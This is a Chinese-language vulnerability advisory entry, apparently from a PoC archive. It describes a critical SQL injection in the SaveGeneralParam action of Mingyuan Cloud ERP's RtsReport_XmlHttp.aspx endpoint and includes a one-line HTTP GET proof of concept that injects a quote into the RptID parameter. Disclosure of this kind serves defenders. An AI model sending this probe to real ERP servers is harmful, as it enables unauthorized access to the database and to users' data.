---
title: 明源云-ERP /Report/RtsReport_XmlHttp.aspx SaveGeneralParam SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 明源云
product: 明源云ERP
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/5Ia5dM_fGj8hww88xmvmxGF3xJPj2d8OTrVgbiKS1IXzxmfDOK3sGQZvAlOaT0L1BWhiy2EqQ4oaD9RgOCHTJrJfWl1hvDgicIPdKavDGOYpqasFnKhm4zQyUfpt7qrzpScLqA
references:
- https://www.ddpoc.com/DVB-2025-9821.html
- https://www.ddpoc.com/DVB-2023-4981.html
- https://ddpoc.com/DVB-2024-6744.html
---

# 明源云-ERP /Report/RtsReport_XmlHttp.aspx SaveGeneralParam SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5Ia5dM_fGj8hww88xmvmxGF3xJPj2d8OTrVgbiKS1IXzxmfDOK3sGQZvAlOaT0L1BWhiy2EqQ4oaD9RgOCHTJrJfWl1hvDgicIPdKavDGOYpqasFnKhm4zQyUfpt7qrzpScLqA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：明源云ERP
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

明源地产ERP是一款专为房地产行业设计的企业资源规划（ERP）系统，旨在帮助房地产企业实现全面的信息化管理，提高运营效率和管理水平。该漏洞存在于/Report/RtsReport_XmlHttp.aspx接口，攻击者可以通过该漏洞获取数据库中的敏感信息（如管理员密码、用户个人信息），甚至可能通过高权限操作获取服务器系统权限。

## PoC

```http
GET /Report/RtsReport_XmlHttp.aspx/?ywtype=SaveGeneralParam&RptID=1';
```

独立文件：[`pocs/2026/2026_明源云-erp-report-rtsreport-xmlhttp-aspx-savegeneralparam-sql-注入漏洞.http`](../../pocs/2026/2026_明源云-erp-report-rtsreport-xmlhttp-aspx-savegeneralparam-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2025-9821.html
- https://www.ddpoc.com/DVB-2023-4981.html
- https://ddpoc.com/DVB-2024-6744.html
